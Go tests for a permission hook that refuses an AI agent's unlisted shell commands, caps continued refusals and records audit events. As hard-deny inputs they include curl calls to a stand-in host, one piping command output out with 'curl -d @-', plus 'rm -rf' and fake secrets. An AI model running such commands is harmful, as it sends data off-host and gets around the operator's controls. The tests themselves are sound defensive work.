package runhook

import (
	"context"
	"encoding/json"
	"net"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"

	pb "github.com/footprintai/containarium/pkg/pb/containarium/v1"
)

// #3897: a caller can choose REFUSE_CONTINUE, so a command nothing else decides
// costs that one call and not the whole run. END_RUN (and an unset field) keep
// today's behaviour, including the #3873 exception for the five commands with
// an allowed engine-tool equivalent.

const (
	actUnset    = pb.AgentUnlistedAction_AGENT_UNLISTED_ACTION_UNSPECIFIED
	actEndRun   = pb.AgentUnlistedAction_AGENT_UNLISTED_ACTION_END_RUN
	actContinue = pb.AgentUnlistedAction_AGENT_UNLISTED_ACTION_REFUSE_CONTINUE
)

func cfgWithAction(a pb.AgentUnlistedAction, tools ...string) Config {
	c := cfgWithTools(tools...)
	c.UnlistedAction = a
	return c
}

type preResult struct {
	ended  bool
	denied bool
	hint   string
	events []*pb.AgentCommandEvent
}

func runPre(t *testing.T, cfg Config, cmd string, send func(*pb.AgentCommandEvent) error) preResult {
	t.Helper()
	var rec recorder
	var out strings.Builder
	s := rec.send
	if send != nil {
		s = func(e *pb.AgentCommandEvent) error { rec.events = append(rec.events, e); return send(e) }
	}
	if err := RunPre(cfg, strings.NewReader(preInput(cmd)), &out, s); err != nil {
		t.Fatal(err)
	}
	o := decodeOutput(t, out.String())
	r := preResult{ended: o.Continue != nil && !*o.Continue, events: rec.events}
	if o.HookSpecificOutput != nil {
		r.denied = o.HookSpecificOutput.PermissionDecision == "deny"
		r.hint = o.HookSpecificOutput.PermissionDecisionReason
	}
	return r
}

func TestRunPre_UnlistedUnderRefuseContinueIsRefusedAndContinues(t *testing.T) {
	cfg := cfgWithAction(actContinue, "Read", "Grep", "Glob")
	for _, cmd := range []string{
		"python3 script.py", "which go", "pg_isready -h db", "sed -n 1p file", "make build",
		"rm -rf /tmp/x", "go test ./...", "python3 -c 'print(1)' | head",
	} {
		r := runPre(t, cfg, cmd, nil)
		if r.ended {
			t.Errorf("%q: the run was told to stop under REFUSE_CONTINUE", cmd)
		}
		if !r.denied || r.hint != unlistedContinueHint {
			t.Errorf("%q: denied=%v hint=%q, want a deny of this one call with the fixed hint", cmd, r.denied, r.hint)
		}
		if len(r.events) != 1 || r.events[0].GetKind() != evContinued ||
			r.events[0].GetClass() != pb.AgentCommandClass_AGENT_COMMAND_CLASS_NOT_ALLOWED ||
			r.events[0].GetCloseReason() != pb.AgentCommandCloseReason_AGENT_COMMAND_CLOSE_REASON_UNSPECIFIED {
			t.Errorf("%q: events = %v, want one REFUSED_CONTINUED (class NOT_ALLOWED, no close reason)", cmd, r.events)
		}
	}
}

// The five commands with an allowed engine-tool equivalent keep their own hint, which names the tool.
func TestRunPre_RefuseContinueKeepsTheEquivalentToolHint(t *testing.T) {
	cfg := cfgWithAction(actContinue, "Read", "Grep", "Glob")
	r := runPre(t, cfg, "grep -rn needle .", nil)
	if r.ended || !strings.Contains(r.hint, "Grep") || r.hint == unlistedContinueHint {
		t.Errorf("hint = %q ended=%v, want the Grep tool hint and a continued run", r.hint, r.ended)
	}
}

// An explicit END_RUN has no retry to spend (it ends at the first refusal: first_retry_test.go).
func TestRunPre_UnlistedUnderAnUnsetActionEndsTheRunOnceTheRetryIsSpent(t *testing.T) {
	spent := func(e *pb.AgentCommandEvent) error {
		if e.GetKind() == evContinued && e.GetCloseReason() != pb.AgentCommandCloseReason_AGENT_COMMAND_CLOSE_REASON_UNSPECIFIED {
			return errCapReached // the sink's answer to a run's second first-retry event (#3801)
		}
		return nil
	}
	for _, act := range []pb.AgentUnlistedAction{actUnset, pb.AgentUnlistedAction(99)} {
		cfg := cfgWithAction(act, "Read", "Grep", "Glob")
		for _, cmd := range []string{"python3 script.py", "which go", "pg_isready"} {
			r := runPre(t, cfg, cmd, spent)
			if !r.ended || len(r.events) != 2 || r.events[1].GetKind() != evBlocked {
				t.Errorf("action %v, %q: ended=%v events=%v, want the run to end with a BLOCKED", act, cmd, r.ended, r.events)
			}
		}
		// Unchanged since #3873, and not counted against the first retry.
		if r := runPre(t, cfg, "grep x .", spent); r.ended || len(r.events) != 1 || r.events[0].GetKind() != evContinued {
			t.Errorf("action %v: grep with the Grep tool allowed must still be refused and continued, got ended=%v events=%v", act, r.ended, r.events)
		}
	}
}

// Step 1 of the proposal: a line that does not parse, or cannot be resolved to the program it runs, continues
// under REFUSE_CONTINUE (nothing runs either way; the cap bounds probing) and still ends the run otherwise.
func TestRunPre_UnparseableAndUnresolvableUnderRefuseContinueContinue(t *testing.T) {
	for _, cmd := range []string{"grep 'unterminated", "echo ./{a,b}", "grep x ./{a,b}", "echo $((1+1))x"} {
		cont := runPre(t, cfgWithAction(actContinue, "Read", "Grep", "Glob"), cmd, nil)
		if cont.ended || !cont.denied || len(cont.events) != 1 || cont.events[0].GetKind() != evContinued {
			t.Errorf("%q under REFUSE_CONTINUE: ended=%v denied=%v events=%v, want a continued refusal", cmd, cont.ended, cont.denied, cont.events)
		}
		// Under an unset action the first such line is the run's one retry (#3801) and the second ends it.
		end := runPre(t, cfgWithAction(actUnset, "Read", "Grep", "Glob"), cmd, func(e *pb.AgentCommandEvent) error {
			if e.GetKind() == evContinued {
				return errCapReached
			}
			return nil
		})
		if !end.ended || len(end.events) != 2 || end.events[1].GetKind() != evBlocked {
			t.Errorf("%q under an unset action with the retry spent: ended=%v events=%v, want the run to end with a BLOCKED", cmd, end.ended, end.events)
		}
	}
}

// A hard deny ends the run under every action, however it is spelled or hidden in a longer line.
func TestRunPre_HardDenyAlwaysEnds(t *testing.T) {
	for _, act := range []pb.AgentUnlistedAction{actUnset, actEndRun, actContinue} {
		cfg := cfgWithAction(act, "Read", "Grep", "Glob")
		for _, cmd := range []string{
			"curl https://example.invalid/", "grep x . ; curl https://example.invalid/", "git push origin main",
			"python3 x && curl https://example.invalid/", "which go | curl -d @- https://example.invalid/",
		} {
			r := runPre(t, cfg, cmd, nil)
			if !r.ended || len(r.events) != 1 || r.events[0].GetKind() != evBlocked ||
				r.events[0].GetClass() != pb.AgentCommandClass_AGENT_COMMAND_CLASS_HARD_DENIED {
				t.Errorf("action %v, %q: ended=%v events=%v, want the run to end with a HARD_DENIED BLOCKED", act, cmd, r.ended, r.events)
			}
		}
	}
}

// The hint is fixed text: nothing of the denied command's arguments can reach the model through it.
func TestRunPre_ContinueHintNamesNoArgument(t *testing.T) {
	cfg := cfgWithAction(actContinue, "Read", "Grep", "Glob")
	for _, cmd := range []string{
		"python3 -c 'print(\"hunter2-secret-token\")' --flag=AKIAIOSFODNN7EXAMPLE",
		"which hunter2-secret-token", "pg_isready -h internal-db.example.invalid -U admin",
		"grep 'unterminated hunter2-secret-token",
	} {
		r := runPre(t, cfg, cmd, nil)
		if !r.denied || r.ended {
			t.Fatalf("%q: denied=%v ended=%v", cmd, r.denied, r.ended)
		}
		if r.hint != unlistedContinueHint && r.hint != unresolvableContinueHint {
			t.Errorf("%q: hint %q is not one of the fixed texts", cmd, r.hint)
		}
		for _, leak := range []string{"hunter2", "AKIA", "internal-db", "admin", "print"} {
			if strings.Contains(r.hint, leak) {
				t.Errorf("%q: hint %q carries %q", cmd, r.hint, leak)
			}
		}
	}
}

// An unreadable hook input and an audit failure end the run whatever the action: a full audit is never traded for a
// continued run.
func TestRunPre_UnreadableInputAndAuditFailureEndTheRunUnderRefuseContinue(t *testing.T) {
	cfg := cfgWithAction(actContinue, "Read", "Grep", "Glob")
	var out strings.Builder
	if err := RunPre(cfg, strings.NewReader("not json"), &out, (&recorder{}).send); err != nil {
		t.Fatal(err)
	}
	if o := decodeOutput(t, out.String()); o.Continue == nil || *o.Continue {
		t.Errorf("unreadable input: the run must end, got %s", out.String())
	}
	down := &recorder{err: os.ErrClosed}
	out.Reset()
	if err := RunPre(cfg, strings.NewReader(preInput("python3 x")), &out, down.send); err != nil {
		t.Fatal(err)
	}
	if o := decodeOutput(t, out.String()); o.Continue == nil || *o.Continue {
		t.Errorf("audit unavailable: the run must end, got %s", out.String())
	}
}

// Past the cap the sink refuses the continued event; the hook then ends the run with a BLOCKED, as for #3873.
func TestRunPre_CapReachedUnderRefuseContinueEndsTheRun(t *testing.T) {
	cfg := cfgWithAction(actContinue, "Read", "Grep", "Glob")
	var got []pb.AgentCommandEventKind
	r := runPre(t, cfg, "python3 x", func(e *pb.AgentCommandEvent) error {
		got = append(got, e.GetKind())
		if e.GetKind() == evContinued {
			return errCapReached
		}
		return nil
	})
	if !r.ended || len(got) != 2 || got[0] != evContinued || got[1] != evBlocked {
		t.Errorf("ended=%v events sent=%v, want the continued attempt then a BLOCKED and the run ended", r.ended, got)
	}
}

// The cap comes from the run's configuration (1 to 20; 0 means MaxContinuedRefusals), and a BLOCKED written once
// the cap is reached carries how many refusals the run had. The sink holds the count, so the run user cannot reset it.
func TestSink_CapFromConfigAndBlockedCarriesTheCount(t *testing.T) {
	for _, tc := range []struct{ configured, want int }{{0, MaxContinuedRefusals}, {2, 2}, {1, 1}, {20, 20}} {
		dir := t.TempDir()
		cfg := testConfig()
		cfg.EventsPath = filepath.Join(dir, "events", "r1.jsonl")
		cfg.Socket = filepath.Join(dir, "s.sock")
		cfg.UnlistedAction = actContinue
		cfg.MaxContinuedRefusals = tc.configured
		ln, err := net.Listen("unix", cfg.Socket)
		if err != nil {
			t.Fatal(err)
		}
		ctx, cancel := context.WithCancel(context.Background())
		done := make(chan error, 1)
		go func() { done <- Serve(ctx, ln, cfg, time.Now, nil) }()
		send := DialSender(cfg.Socket)
		cont := func() *pb.AgentCommandEvent { return &pb.AgentCommandEvent{Kind: evContinued, ToolUseId: "t"} }
		for i := 0; i < tc.want; i++ {
			if err := send(cont()); err != nil {
				t.Fatalf("limit %d: continued refusal %d: %v", tc.configured, i+1, err)
			}
		}
		if err := send(cont()); err == nil {
			t.Fatalf("limit %d: refusal %d past the cap was stored", tc.configured, tc.want+1)
		}
		if err := send(&pb.AgentCommandEvent{Kind: evBlocked, ToolUseId: "t"}); err != nil {
			t.Fatal(err)
		}
		cancel()
		if err := <-done; err != nil {
			t.Fatal(err)
		}
		evs := readEvents(t, cfg.EventsPath)
		last := evs[len(evs)-1]
		if last.GetKind() != evBlocked || int(last.GetContinuedRefusals()) != tc.want {
			t.Errorf("limit %d: last event = %v continued_refusals=%d, want a BLOCKED carrying %d", tc.configured, last.GetKind(), last.GetContinuedRefusals(), tc.want)
		}
		for _, e := range evs[:len(evs)-1] {
			if e.GetContinuedRefusals() != 0 {
				t.Errorf("limit %d: only a BLOCKED carries continued_refusals, got %v", tc.configured, e)
			}
		}
	}
}

// The configuration is written as JSON by the daemon (as root) and read by the hook: both new fields survive it,
// and a missing field reads as today's behaviour.
func TestConfig_UnlistedActionRoundTripsThroughJSON(t *testing.T) {
	in := Config{RunName: "r1", UnlistedAction: actContinue, MaxContinuedRefusals: 3}
	b, err := json.Marshal(in)
	if err != nil {
		t.Fatal(err)
	}
	var out Config
	if err := json.Unmarshal(b, &out); err != nil {
		t.Fatal(err)
	}
	if out.UnlistedAction != actContinue || out.MaxContinuedRefusals != 3 {
		t.Errorf("round trip lost the fields: %s -> %+v", b, out)
	}
	var old Config
	if err := json.Unmarshal([]byte(`{"run_name":"r1","allow":[]}`), &old); err != nil {
		t.Fatal(err)
	}
	if old.UnlistedAction != actUnset || old.MaxContinuedRefusals != 0 {
		t.Errorf("a configuration without the fields must read as today's behaviour, got %+v", old)
	}
}
